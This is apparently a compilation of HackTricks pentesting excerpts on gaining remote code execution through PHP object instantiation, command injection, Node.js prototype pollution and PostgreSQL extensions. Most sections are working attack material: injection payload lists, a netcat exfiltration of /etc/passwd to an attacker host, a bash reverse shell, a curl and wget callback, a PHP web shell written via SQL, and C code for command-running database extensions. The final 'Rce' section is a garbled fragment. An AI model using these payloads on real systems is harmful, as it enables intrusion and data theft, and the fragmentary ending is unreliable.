> Source: HackTricks

---

## **SSRF + Phar Deserialization**

The `SplFileObject` constructor can provide an SSRF primitive when the requested stream wrapper is enabled; HTTP/FTP URL wrappers also depend on `allow_url_fopen`.

```php
new SplFileObject('http://attacker.com/');
```

Before PHP 8.0, filesystem operations on a `phar://` URL could automatically deserialize Phar metadata and turn SSRF/file-operation primitives into object injection. PHP 8.0 stopped automatic metadata unserialization, so later versions require an explicit `Phar::getMetadata()` path or another gadget.

> Source: HackTricks

---

## **SoapClient/SimpleXMLElement XXE**

Versions of PHP up to 5.3.22 and 5.4.12 were susceptible to XXE attacks through the `SoapClient` and `SimpleXMLElement` constructors, contingent on the version of libxml2.

> Source: HackTricks

---

## RCE via Custom Classes or Autoloading

The syntax `new $a($b)` is used to instantiate an object where **`$a`** represents the class name and **`$b`** is the first argument passed to the constructor. These variables can be sourced from user inputs like GET/POST, where they may be strings or arrays, or from JSON, where they might present as other types. Consider the code snippet below: ```php class App { function __construct ($cmd) { system($cmd); } } class App2 { function App2 ($cmd) { system($cmd); } } $a = $_GET['a']; $b = $_GET['b']; new $a($b); ``` In this instance, setting `$a` to `App` and `$b` to a system command (for example, `uname -a`) executes that command. `App2` demonstrates PHP's legacy same-name constructor: it is deprecated in PHP 7 and is not treated as a constructor in PHP 8, so that branch is version-specific. **Autoloading functions** can be exploited if no such classes are directly accessible. These functions automatically load classes from files when needed and can be defined with `spl_autoload_register`; the example also retains legacy `__autoload`, which was deprecated in PHP 7.2 and removed in PHP 8.0. ```php spl_autoload_register(function ($class_name) { include './../classes/' . $class_name . …
```

> Source: HackTricks

---

## RCE via Imagick Extension

In the analysis of a **project's dependencies**, it was discovered that **Imagick** could be leveraged for **command execution** by instantiating new objects. This presents an opportunity for exploiting vulnerabilities.

> Source: HackTricks

---

## PHP Crash + Brute Force

A method described in the [**original writeup**](https://swarm.ptsecurity.com/exploiting-arbitrary-object-instantiations/) involves uploading files that trigger a server crash before deletion. By brute-forcing the name of the temporary file, it becomes possible for Imagick to execute arbitrary PHP code. However, this technique was found to be effective only in an outdated version of ImageMagick.

> Source: HackTricks

---

## VID parser

The VID parser capability of writing content to any specified path in the filesystem was identified. This could lead to the placement of a PHP shell in a web-accessible directory, achieving Remote Code Execution (RCE).

> Source: HackTricks

---

## VID Parser + File Upload

It's noted that PHP temporarily stores uploaded files in `/tmp/phpXXXXXX`. The VID parser in Imagick, utilizing the **msl** protocol, can handle wildcards in file paths, facilitating the transfer of the temporary file to a chosen location. This method offers an additional approach to achieve arbitrary file writing within the filesystem.

> Source: HackTricks

---

## Yii / Craft CMS config-array object creation

Craft CMS CVE-2025-32432 is a good real-world example of a broader Yii abuse pattern: if attacker-controlled arrays reach a Yii constructor or `Yii::createObject()`-style sink, **behavior attachment and class selection can become an object-instantiation primitive**. Two config features are especially interesting: - `as <name>` attaches a behavior, so nested arrays are treated as object configs. - In vulnerable Yii 2 builds before **2.0.52**, `__class` can take precedence over a validated `class`, so checking only `class` is bypassable. Minimal pattern:

```json
{ "as session": { "class": "safe\ExpectedBehavior", "__class": "GuzzleHttp\Psr7\FnStream", "__construct()": [[]], "_fn_close": "phpinfo" } }
```

If `phpinfo()` runs when the object is closed or destroyed, you have confirmed **arbitrary Yii class instantiation plus callable control** without needing a full RCE chain.

> Source: HackTricks

---

## `yii\rbac\PhpManager` as a file-evaluation gadget

`yii\rbac\PhpManager` expects `itemFile` to point to a **PHP script** containing authorization items. If you can instantiate it with controlled constructor data, you can turn **any readable attacker-influenced PHP file** into code execution:

```json
{ "as exploit": { "class": "safe\ExpectedBehavior", "__class": "yii\rbac\PhpManager", "__construct()": [{ "itemFile": "/var/lib/php/sessions/sess_<PHPSESSID>" }] } }
```

Useful file sources include: - File-based PHP sessions such as `/var/lib/php/sessions/sess_<PHPSESSID>` - Web / PHP error logs - Uploaded files or predictable temporary files

> Source: HackTricks

---

## Command Injection/Execution

```bash
#Both Unix and Windows supported ls||id; ls ||id; ls|| id; ls || id # Execute both ls|id; ls |id; ls| id; ls | id # Execute both (using a pipe) ls&&id; ls &&id; ls&& id; ls && id # Execute 2º if 1º finish ok ls&id; ls &id; ls& id; ls & id # Execute both but you can only see the output of the 2º ls %0A id # %0A Execute both (RECOMMENDED) ls%0abash%09-c%09"id"%0a # (Combining new lines and tabs) #Only unix supported `ls` # `` $(ls) # $() ls; id # ; Chain commands ls${LS_COLORS:10:1}${IFS}id # Might be useful #Not executed but may be interesting > /var/www/html/out.txt #Try to redirect the output to a file < /etc/passwd #Try to send some input to the command
```

> Source: HackTricks

---

## **Restriction Bypasses**

If you are trying to execute **arbitrary commands inside a linux machine** you will be interested to read about this **Bypasses:**

> Source: HackTricks

---

## Argument/Option injection via leading hyphen (argv, no shell metacharacters)

Not all injections require shell metacharacters. If the application passes untrusted strings as arguments to a system utility (even with `execve`/`execFile` and no shell), many programs will still parse any argument that begins with `-` or `--` as an option. This lets an attacker flip modes, change output paths, or trigger dangerous behaviors without ever breaking into a shell. Typical places where this appears: - Embedded web UIs/CGI handlers that build commands like `ping <user>`, `tcpdump -i <iface> -w <file>`, `curl <url>`, etc. - Centralized CGI routers (e.g., `/cgi-bin/<something>.cgi` with a selector parameter like `topicurl=<handler>`) where multiple handlers reuse the same weak validator. - Administrative wrappers such as ISPConfig helpers, where a low-privilege web action may pass filenames or options into privileged utilities. What to try: - Provide values that start with `-`/`--` to be consumed as flags by the downstream tool. - Abuse flags that change behavior or write files, for example: - `ping`: `-f`/`-c 100000` to stress the device (DoS) - `curl`: `-o /tmp/x` to write arbitrary paths, `-K <url>` to load attacker-controlled config - `tcpdump`: `-G 1 -W 1 -z …

> Source: HackTricks

---

## Node.js `child_process.exec` vs `execFile`

When auditing JavaScript/TypeScript back-ends you will often encounter the Node.js `child_process` API.

```javascript
// Vulnerable: user-controlled variables interpolated inside a template string const { exec } = require('child_process'); exec(`/usr/bin/do-something --id_user ${id_user} --payload '${JSON.stringify(payload)}'`, (err, stdout) => { /* … */ });
```

`exec()` spawns a **shell** (`/bin/sh -c`), so characters with special meaning to that shell (backticks, `;`, `&&`, `|`, `$()`, and others) can cause **command injection** when untrusted input is concatenated into the command string. PHP's `proc_open()` presents the same risk when passed a shell command string instead of a safely separated argument array. **Mitigation:** use `execFile()` (or `spawn()` without the `shell` option) and provide **each argument as a separate array element** so no shell is involved:

```javascript
const { execFile } = require('child_process'); execFile('/usr/bin/do-something', [ '--id_user', id_user, '--payload', JSON.stringify(payload) ]);
```

Real-world case: *Synology Photos* ≤ 1.7.0-0794 was exploitable through an unauthenticated WebSocket event that placed attacker controlled data into …

> Source: HackTricks

---

## PHP rule engines with `runkit` enabled

Some applications implement admin-only “rule engines” by **executing attacker-supplied PHP**. If the environment enables the `runkit` extension, an attacker can redefine or inject functions at runtime and escalate a logic-only rule editor into **full PHP RCE**. Indicators: - Admin UI accepts PHP-like “rules” that are evaluated. - `runkit` / `runkit7` is loaded (`phpinfo()` or `extension_loaded('runkit')`). Abuse example (redefine a function used by the rules to execute a command):

```php
<?php runkit_function_redefine('checkBid', '$bid', 'system($_GET["cmd"]); return true;');
```

If the rule content is stored and evaluated later, it becomes a persistent RCE primitive within the web context.

> Source: HackTricks

---

## Parameters

Here are the top 25 parameters that could be vulnerable to code injection and similar RCE vulnerabilities (from [link](https://twitter.com/trbughunters/status/1283133356922884096)):

```
?cmd={payload} ?exec={payload} ?command={payload} ?execute{payload} ?ping={payload} ?query={payload} ?jump={payload} ?code={payload} ?reg={payload} ?do={payload} ?func={payload} ?arg={payload} ?option={payload} ?load={payload} ?process={payload} ?step={payload} ?read={payload} ?function={payload} ?req={payload} ?feature={payload} ?exe={payload} ?module={payload} ?payload={payload} ?run={payload} ?print={payload}
```

> Source: HackTricks

---

## Time based data exfiltration

Extracting data: char by char

```
swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi real 0m5.007s user 0m0.000s sys 0m0.000s swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi real 0m0.002s user 0m0.000s sys 0m0.000s
```

> Source: HackTricks

---

## PaperCut NG/MF SetupCompleted auth bypass -> print scripting RCE

- Vulnerable NG/MF builds (e.g., 22.0.5 Build 63914) expose `/app?service=page/SetupCompleted`; browsing there and clicking **Login** returns a valid `JSESSIONID` without credentials (authentication bypass in the setup flow). - In **Options → Config Editor**, set `print-and-device.script.enabled=Y` and `print.script.sandboxed=N` to turn on printer scripting and disable the sandbox. - In the printer **Scripting** tab, enable the script and keep `printJobHook` defined to avoid validation errors, but place the payload **outside** the function so it executes immediately when you click **Apply** (no print job needed):

```js
function printJobHook(inputs, actions) {} cmd = ["bash","-c","curl http://attacker/hit"]; java.lang.Runtime.getRuntime().exec(cmd);
```

- Swap the callback for a reverse shell; if the UI/PoC cannot handle pipes/redirects, stage a payload with one command and exec it with a second request. - Horizon3's [CVE-2023-27350.py](https://github.com/horizon3ai/CVE-2023-27350/blob/main/CVE-2023-27350.py) automates the auth bypass, config flips, command execution, and rollback—run it through an upstream proxy (e.g., `proxychains` → Squid) when the service is only reachable …

> Source: HackTricks

---

## What Is Command Injection?

A **command injection** permits the execution of arbitrary operating system commands by an attacker on the server hosting an application. As a result, the application and all its data can be fully compromised. The execution of these commands typically allows the attacker to gain unauthorized access or control over the application's environment and underlying system.

> Source: HackTricks

---

## Context

Depending on **where your input is being injected** you may need to **terminate the quoted context** (using `"` or `'`) before the commands.

> Source: HackTricks

---

## Filesystem-less PP2RCE via `--import` (Node ≥ 19)

NODE_OPTIONS = `--import ${payload}`; // any key that will force spawn (fork) – same as earlier examples fork("./a_file.js"); ``` Abusing the vulnerable merge/clone sink shown at the top of the page: ```javascript USERINPUT = JSON.parse('{"__proto__":{"NODE_OPTIONS":"--import data:text/javascript;base64,cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWNTeW5jKCd0b3VjaCBcL3RtcFwvcHAycmNlX2ltcG9ydCcp"}}'); clone(USERINPUT); // Gadget trigger fork("./a_file.js"); // → creates /tmp/pp2rce_import ```
```

> Source: HackTricks

---

## Forcing Spawn

In the previous examples, triggering the gadget requires functionality that **calls `spawn`** (the command-execution methods in **`child_process`** ultimately call it). The previous example contained such a call, but the target application may not.

> Source: HackTricks

---

## Controlling a require file path

In this [**other writeup**](https://blog.sonarsource.com/blitzjs-prototype-pollution/), the user can control the file path on which **`require`** will operate. In that scenario, the attacker needs to **find a `.js` file on the system** that will **execute a spawn method when imported.**\ Some examples of common files calling a spawn function when imported are: - /path/to/npm/scripts/changelog.js - /opt/yarn-v1.22.19/preinstall.js - Find **more files below** The following simple script will search for **calls** from **child_process** **without any padding** (to avoid showing calls inside functions):

```bash
find / -name "*.js" -type f -exec grep -l "child_process" {} \; 2>/dev/null | while read file_path; do grep --with-filename -nE "^[a-zA-Z].*(exec\(|execFile\(|fork\(|spawn\(|execFileSync\(|execSync\(|spawnSync\()" "$file_path" | grep -v "require(" | grep -v "function " | grep -v "util.deprecate" | sed -E 's/.{255,}.*//' done # Note that this way of finding child_process executions just importing might not find valid scripts as functions called in the root containing child_process calls won't be found.
```

Interesting files found by previous script - …

> Source: HackTricks

---

## Absolute require

If the performed require is **absolute** (`require("bytes")`) and the **package doesn't contain main** in the `package.json` file, you can **pollute the `main` attribute** and make the **require execute a different file**.

```javascript
// Create a file called malicious.js in /tmp // Contents of malicious.js in the other tab // Install package bytes (it doesn't have a main in package.json) // npm install bytes // Manual Pollution b = {} b.__proto__.main = "/tmp/malicious.js" // Trigger gadget var proc = require("bytes") // This should execute the file /tmp/malicious.js // The relative path doesn't even need to exist // Abusing the vulnerable code USERINPUT = JSON.parse( '{"__proto__": {"main": "/tmp/malicious.js", "NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce_absolute\\").toString())//"}}' ) clone(USERINPUT) var proc = require("bytes") // This should execute the file /tmp/malicious.js wich create the file /tmp/pp2rec
```

```javascript
const { fork } = require("child_process") console.log("Hellooo from malicious") fork("anything")
```

> Source: HackTricks

---

## Relative require - 1

If a **relative path** is loaded instead of an absolute path, you can make node **load a different path**:

```javascript
// Create a file called malicious.js in /tmp // Contents of malicious.js in the other tab // Manual Pollution b = {} b.__proto__.exports = { ".": "./malicious.js" } b.__proto__["1"] = "/tmp" // Trigger gadget var proc = require("./relative_path.js") // This should execute the file /tmp/malicious.js // The relative path doesn't even need to exist // Abusing the vulnerable code USERINPUT = JSON.parse( '{"__proto__": {"exports": {".": "./malicious.js"}, "1": "/tmp", "NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce_exports_1\\").toString())//"}}' ) clone(USERINPUT) var proc = require("./relative_path.js") // This should execute the file /tmp/malicious.js wich create the file /tmp/pp2rec
```

```javascript
const { fork } = require("child_process") console.log("Hellooo from malicious") fork("/path/to/anything")
```

> Source: HackTricks

---

## Relative require - 2

```javascript
// Create a file called malicious.js in /tmp // Contents of malicious.js in the other tab // Manual Pollution b = {} b.__proto__.data = {} b.__proto__.data.exports = { ".": "./malicious.js" } b.__proto__.path = "/tmp" b.__proto__.name = "./relative_path.js" //This needs to be the relative path that will be imported in the require // Trigger gadget var proc = require("./relative_path.js") // This should execute the file /tmp/malicious.js // The relative path doesn't even need to exist // Abusing the vulnerable code USERINPUT = JSON.parse( '{"__proto__": {"data": {"exports": {".": "./malicious.js"}}, "path": "/tmp", "name": "./relative_path.js", "NODE_OPTIONS": "--require /proc/self/cmdline", "argv0": "console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce_exports_path\\").toString())//"}}' ) clone(USERINPUT) var proc = require("./relative_path.js") // This should execute the file /tmp/malicious.js wich create the file /tmp/pp2rec
```

```javascript
const { fork } = require("child_process") console.log("Hellooo from malicious") fork("/path/to/anything")
```

> Source: HackTricks

---

## Relative require - 3

Similar to the previous one, this was found in [**this writeup**](https://blog.huli.tw/2022/12/26/en/ctf-2022-web-js-summary/#balsn-ctf-2022-2linenodejs).

```javascript
// Requiring /opt/yarn-v1.22.19/preinstall.js Object.prototype["data"] = { exports: { ".": "./preinstall.js", }, name: "./usage", } Object.prototype["path"] = "/opt/yarn-v1.22.19" Object.prototype.shell = "node" Object.prototype["npm_config_global"] = 1 Object.prototype.env = { NODE_DEBUG: "console.log(require('child_process').execSync('wget${IFS}https://webhook.site?q=2').toString());process.exit()//", NODE_OPTIONS: "--require=/proc/self/environ", } require("./usage.js")
```

> Source: HackTricks

---

## **Poisoning `__proto__`**

> [!WARNING] > Note that due to how the **`normalizeSpawnArguments`** function from the **`child_process`** library of node works, when something is called in order to **set a new env variable** for the process you just need to **pollute anything**.\ > For example, if you do `__proto__.avar="valuevar"` the process will be spawned with a var called `avar` with value `valuevar`. > > However, in order for the **env variable to be the first one** you need to **pollute** the **`.env` attribute** and (only in some methods) that var will be the **first one** (allowing the attack). > > That's why **`NODE_OPTIONS`** is **not inside `.env`** in the following attack. ```javascript const { execSync, fork } = require("child_process") // Manual Pollution b = {} b.__proto__.env = { EVIL: "console.log(require('child_process').execSync('touch /tmp/pp2rce').toString())//", } b.__proto__.NODE_OPTIONS = "--require /proc/self/environ" // Trigger gadget var proc = fork("./a_file.js") // This should create the file /tmp/pp2rec // Abusing the vulnerable code USERINPUT = JSON.parse( '{"__proto__": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { …
```

> Source: HackTricks

---

## Dynamic-key grouping (`??=`) to Git SSH RCE

When auditing object-building code, look beyond recursive merge functions for grouping patterns that use untrusted strings as keys on ordinary objects. If both keys and the value are attacker-controlled, the following pattern is a direct pollution source:

```javascript
const grouped = {} for (const { groupKey, fieldKey, value } of userFields) { grouped[groupKey] ??= {} grouped[groupKey][fieldKey] = value }
```

With `groupKey = "__proto__"`, the first lookup invokes the inherited `__proto__` getter and returns `Object.prototype`. Because that value is not nullish, `??=` does not create an own property; the next statement becomes `Object.prototype[fieldKey] = value`. The mutation remains even if later validation, an API call, or the surrounding workflow step fails, so inspect side effects that occur before error-prone operations. A useful external-process gadget is **Git over SSH**. In the demonstrated n8n chain, polluting `GIT_SSH_COMMAND` was inherited by a plain environment object created through `simple-git`, propagated to the spawned Git process, and interpreted by Git through the shell when cloning an SSH-style remote. The exact child-process/library path is version-dependent: …

> Source: HackTricks

---

## Poisoning `constructor.prototype`

```javascript
const { execSync, fork } = require("child_process") // Manual Pollution b = {} b.constructor.prototype.env = { EVIL: "console.log(require('child_process').execSync('touch /tmp/pp2rce2').toString())//", } b.constructor.prototype.NODE_OPTIONS = "--require /proc/self/environ" proc = fork("a_file.js") // This should create the file /tmp/pp2rec2 // Abusing the vulnerable code USERINPUT = JSON.parse( '{"constructor": {"prototype": {"NODE_OPTIONS": "--require /proc/self/environ", "env": { "EVIL":"console.log(require(\\"child_process\\").execSync(\\"touch /tmp/pp2rce2\\").toString())//"}}}}' ) clone(USERINPUT) var proc = fork("a_file.js") // This should create the file /tmp/pp2rec2
```

> Source: HackTricks

---

## PP2RCE vuln child_process functions

In this section where are going to analyse **each function from `child_process`** to execute code and see if we can use any technique to force that function to execute code: exec exploitation ```javascript // environ trick - not working // It's not possible to pollute the .env attr to create a first env var // because options.env is null (not undefined) // cmdline trick - working with small variation // Working after kEmptyObject (fix) const { exec } = require("child_process") p = {} p.__proto__.shell = "/proc/self/exe" //You need to make sure the node executable is executed p.__proto__.argv0 = "console.log(require('child_process').execSync('touch /tmp/exec-cmdline').toString())//" p.__proto__.NODE_OPTIONS = "--require /proc/self/cmdline" var proc = exec("something") // stdin trick - not working // Not using stdin // Windows // Working after kEmptyObject (fix) const { exec } = require("child_process") p = {} p.__proto__.shell = "\\\\127.0.0.1\\C$\\Windows\\System32\\calc.exe" var proc = exec("something") ``` execFile exploitation ```javascript // environ trick - not working // It's not possible to pollute the .en attr to create a first env var // cmdline trick - working with a big …
```

> Source: HackTricks

---

## PostgreSQL Extensions

PostgreSQL has been developed with extensibility as a core feature, allowing it to seamlessly integrate extensions as if they were built-in functionalities. These extensions, essentially libraries written in C, enrich the database with additional functions, operators, or types. From version 8.1 onwards, a specific requirement is imposed on the extension libraries: they must be compiled with a special header. Without this, PostgreSQL will not execute them, ensuring only compatible and potentially secure extensions are used. Also, keep in mind that **if you don't know how to** [**upload files to the victim abusing PostgreSQL you should read this post.**](big-binary-files-upload-postgresql.md)

> Source: HackTricks

---

## RCE in Linux

**For more information check: [https://www.dionach.com/blog/postgresql-9-x-remote-command-execution/](https://www.dionach.com/blog/postgresql-9-x-remote-command-execution/)** The execution of system commands from PostgreSQL 8.1 and earlier versions is a process that has been clearly documented and is straightforward. It's possible to use this: [Metasploit module](https://www.rapid7.com/db/modules/exploit/linux/postgres/postgres_payload). ```sql CREATE OR REPLACE FUNCTION system (cstring) RETURNS integer AS '/lib/x86_64-linux-gnu/libc.so.6', 'system' LANGUAGE 'c' STRICT; SELECT system('cat /etc/passwd | nc <attacker IP> <attacker port>'); # You can also create functions to open and write files CREATE OR REPLACE FUNCTION open(cstring, int, int) RETURNS int AS '/lib/libc.so.6', 'open' LANGUAGE 'C' STRICT; CREATE OR REPLACE FUNCTION write(int, cstring, int) RETURNS int AS '/lib/libc.so.6', 'write' LANGUAGE 'C' STRICT; CREATE OR REPLACE FUNCTION close(int) RETURNS int AS '/lib/libc.so.6', 'close' LANGUAGE 'C' STRICT; ``` Write binary file from base64 To write a binary into a file in postgres you might need to use base64, this will be helpful for that matter: ```sql CREATE OR REPLACE …
```

> Source: HackTricks

---

## Compile the library

Get the PsotgreSQL version with:

```sql
SELECT version(); PostgreSQL 9.6.3 on x86_64-pc-linux-gnu, compiled by gcc (Debian 6.3.0-18) 6.3.0 20170516, 64-bit
```

For compatibility, it is essential that the major versions align. Therefore, compiling a library with any version within the 9.6.x series should ensure successful integration. To install that version in your system:

```bash
apt install postgresql postgresql-server-dev-9.6
```

And compile the library:

```c
//gcc -I$(pg_config --includedir-server) -shared -fPIC -o pg_exec.so pg_exec.c #include <string.h> #include "postgres.h" #include "fmgr.h" #ifdef PG_MODULE_MAGIC PG_MODULE_MAGIC; #endif PG_FUNCTION_INFO_V1(pg_exec); Datum pg_exec(PG_FUNCTION_ARGS) { char* command = PG_GETARG_CSTRING(0); PG_RETURN_INT32(system(command)); }
```

Then upload the compiled library and execute commands with:

```bash
CREATE FUNCTION sys(cstring) RETURNS int AS '/tmp/pg_exec.so', 'pg_exec' LANGUAGE C STRICT; SELECT sys('bash -c "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"'); # The doubled single quotes are needed to escape quotes
```

You can find this **library precompiled** to several different PostgreSQL versions and even can **automate this …

> Source: HackTricks

---

## RCE in Windows

The following DLL takes as input the **name of the binary** and the **number** of **times** you want to execute it and executes it:

```c
#include "postgres.h" #include <string.h> #include "fmgr.h" #include "utils/geo_decls.h" #include <stdio.h> #include "utils/builtins.h" #ifdef PG_MODULE_MAGIC PG_MODULE_MAGIC; #endif /* Add a prototype marked PGDLLEXPORT */ PGDLLEXPORT Datum pgsql_exec(PG_FUNCTION_ARGS); PG_FUNCTION_INFO_V1(pgsql_exec); /* this function launches the executable passed in as the first parameter in a FOR loop bound by the second parameter that is also passed*/ Datum pgsql_exec(PG_FUNCTION_ARGS) { /* convert text pointer to C string */ #define GET_STR(textp) DatumGetCString(DirectFunctionCall1(textout, PointerGetDatum(textp))) /* retrieve the second argument that is passed to the function (an integer) that will serve as our counter limit*/ int instances = PG_GETARG_INT32(1); for (int c = 0; c < instances; c++) { /*launch the process passed in the first parameter*/ ShellExecute(NULL, "open", GET_STR(PG_GETARG_TEXT_P(0)), NULL, NULL, 1); } PG_RETURN_VOID(); }
```

You can find the DLL compiled in this zip: pgsql_exec.zip You can indicate to this DLL **which binary to …

> Source: HackTricks

---

## RCE in newer PostgreSQL versions

In the **latest versions** of PostgreSQL, restrictions have been imposed where the `superuser` is **prohibited** from **loading** shared library files except from specific directories, such as `C:\Program Files\PostgreSQL\11\lib` on Windows or `/var/lib/postgresql/11/lib` on \*nix systems. These directories are **secured** against write operations by either the NETWORK_SERVICE or postgres accounts. Despite these restrictions, it's possible for an authenticated database `superuser` to **write binary files** to the filesystem using "large objects." This capability extends to writing within the `C:\Program Files\PostgreSQL\11\data` directory, which is essential for database operations like updating or creating tables. A significant vulnerability arises from the `CREATE FUNCTION` command, which **permits directory traversal** into the data directory. Consequently, an authenticated attacker could **exploit this traversal** to write a shared library file into the data directory and then **load it**. This exploit enables the attacker to execute arbitrary code, achieving native code execution on the system.

> Source: HackTricks

---

## Attack flow

First of all you need to **use large objects to upload the dll**. You can see how to do that here: Once you have uploaded the extension (with the name of poc.dll for this example) to the data directory you can load it with: ```c create function connect_back(text, integer) returns void as '../data/poc', 'connect_back' language C strict; select connect_back('192.168.100.54', 1234); ``` _Note that you don't need to append the `.dll` extension as the create function will add it._ For more information **read the**[ **original publication here**](https://srcincite.io/blog/2020/06/26/sql-injection-double-uppercut-how-to-achieve-remote-code-execution-against-postgresql.html)**.**\ In that publication **this was the** [**code use to generate the postgres extension**](https://github.com/sourceincite/tools/blob/master/pgpwn.c) (_to learn how to compile a postgres extension read any of the previous versions_).\ In the same page this **exploit to automate** this technique was given: ```python #!/usr/bin/env python3 import sys if len(sys.argv) != 4: print("(+) usage %s <connectback> <port> <dll/so>" % sys.argv[0]) print("(+) eg: %s 192.168.100.54 1234 si-x64-12.dll" % sys.argv[0]) sys.exit(1) …
```

> Source: HackTricks

---

## PostgreSQL Languages

The PostgreSQL database you got access to may have different **scripting languages installed** that you could abuse to **execute arbitrary code**. You can **get them running**:

```sql
\dL * SELECT lanname,lanpltrusted,lanacl FROM pg_language;
```

Most of the scripting languages you can install in PostgreSQL have **2 flavours**: the **trusted** and the **untrusted**. The **untrusted** will have a name **ended in "u"** and will be the version that will allow you to **execute code** and use other interesting functions. This are languages that if installed are interesting: - **plpythonu** - **plpython3u** - **plperlu** - **pljavaU** - **plrubyu** - ... (any other programming language using an insecure version) > [!WARNING] > If you find that an interesting language is **installed** but **untrusted** by PostgreSQL (**`lanpltrusted`** is **`false`**) you can try to **trust it** with the following line so no restrictions will be applied by PostgreSQL: > >

```sql
> UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu'; > # To check your permissions over the table pg_language > SELECT * FROM information_schema.table_privileges WHERE table_name = 'pg_language'; >
```

> …

> Source: HackTricks

---

## plpythonu/plpython3u

```sql CREATE OR REPLACE FUNCTION exec (cmd text) RETURNS VARCHAR(65535) stable AS $$ import os return os.popen(cmd).read() #return os.execve(cmd, ["/usr/lib64/pgsql92/bin/psql"], {}) $$ LANGUAGE 'plpythonu'; SELECT cmd("ls"); #RCE with popen or execve ``` ```sql CREATE OR REPLACE FUNCTION get_user (pkg text) RETURNS VARCHAR(65535) stable AS $$ import os return os.getlogin() $$ LANGUAGE 'plpythonu'; SELECT get_user(""); #Get user, para is useless ``` ```sql CREATE OR REPLACE FUNCTION lsdir (dir text) RETURNS VARCHAR(65535) stable AS $$ import json from os import walk files = next(walk(dir), (None, None, [])) return json.dumps({"root": files[0], "dirs": files[1], "files": files[2]})[:65535] $$ LANGUAGE 'plpythonu'; SELECT lsdir("/"); #List dir ``` ```sql CREATE OR REPLACE FUNCTION findw (dir text) RETURNS VARCHAR(65535) stable AS $$ import os def my_find(path): writables = [] def find_writable(path): if not os.path.isdir(path): return if os.access(path, os.W_OK): writables.append(path) if not os.listdir(path): return else: for item in os.listdir(path): find_writable(os.path.join(path, item)) find_writable(path) return writables return ", ".join(my_find(dir)) $$ LANGUAGE …
```

> Source: HackTricks

---

## Telephony tapsrv Arbitrary DWORD Write to RCE (TAPI Server Mode)

When the Windows Telephony service (TapiSrv, `tapisrv.dll`) is configured as a **TAPI server**, it exposes the **`tapsrv` MSRPC interface over the `\pipe\tapsrv` named pipe** to authenticated SMB clients. CVE-2026-20931 in asynchronous event delivery lets an attacker turn a purported mailslot handle into a **controlled 4-byte write to a pre-existing file writable by `NETWORK SERVICE`**. The published chain overwrites the Telephony administrator list, then reaches an administrator-only DLL load and executes as `NETWORK SERVICE`.

> Source: HackTricks

---

## Attack Surface

- **Remote exposure only when enabled**: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Telephony\Server\DisableSharing` must allow sharing (or configured via `TapiMgmt.msc` / `tcmsetup /c <server>`). By default `tapsrv` is local-only. - Interface: MS-TRP (`tapsrv`) over **SMB named pipe**, so the attacker needs valid SMB auth. - Service account: `NETWORK SERVICE` (manual start, on-demand).

> Source: HackTricks

---

## Hardening / Detection Notes

- Install the Microsoft security update for CVE-2026-20931. Independently disable TAPI server mode unless required and block remote access to `\pipe\tapsrv`. - Enforce mailslot namespace validation (`\\*\MAILSLOT\`) before opening client-supplied paths. - Lock down `C:\Windows\TAPI\tsec.ini` ACLs and monitor changes; alert on `GetUIDllName` calls loading non-default paths.

> Source: HackTricks

---

## Primitive: Mailslot Path Confusion → Arbitrary DWORD Write

- `ClientAttach(pszDomainUser, pszMachine, ...)` initializes async event delivery. In pull mode, the service does:

```c
CreateFileW(pszDomainUser, GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
```

without validating that `pszDomainUser` is a mailslot path (`\\*\MAILSLOT\...`). Any **existing filesystem path** writable by `NETWORK SERVICE` is accepted. - Every async event write stores a single **`DWORD` = `InitContext`** (attacker-controlled in the subsequent `Initialize` request) to the opened handle, yielding **write-what/write-where (4 bytes)**.

> Source: HackTricks

---

## Rce

($_GET['cmd']); ?> 2- http://example.com/index.php?page=/var/log/apache2/access.log&cmd=id RCE via cron jobs https://r0b0ts.medium.com/how-i-can-trigger-remote-code-execution-via-cron-job-b7d9d7dc9372 <<Blind RCE>> https://example.com?id=some_id; sleep 10 >> because we won't actually see a response -- the technique:- root@r000t:~# whoami root root@r000t:~# if [ $(whoami | cut -c 1) = "a" ]; then sleep 3; fi root@r000t:~# if [ $(whoami | cut -c 1) = "r" ]; then sleep 3; fi >> SQLi RCE: UNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php' http://target.com/shell.php?cmd=id sqlmap -u "<https://target.com/assets/modules/query/fetch?data=VXNlckxvZ2luU3RhdHVzPTE=>" --batch --level=5 --risk=3 --tamper=base64encode --technique=BEUSTQUNION SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE '/var/www/html/shell.php'

---

## Rce

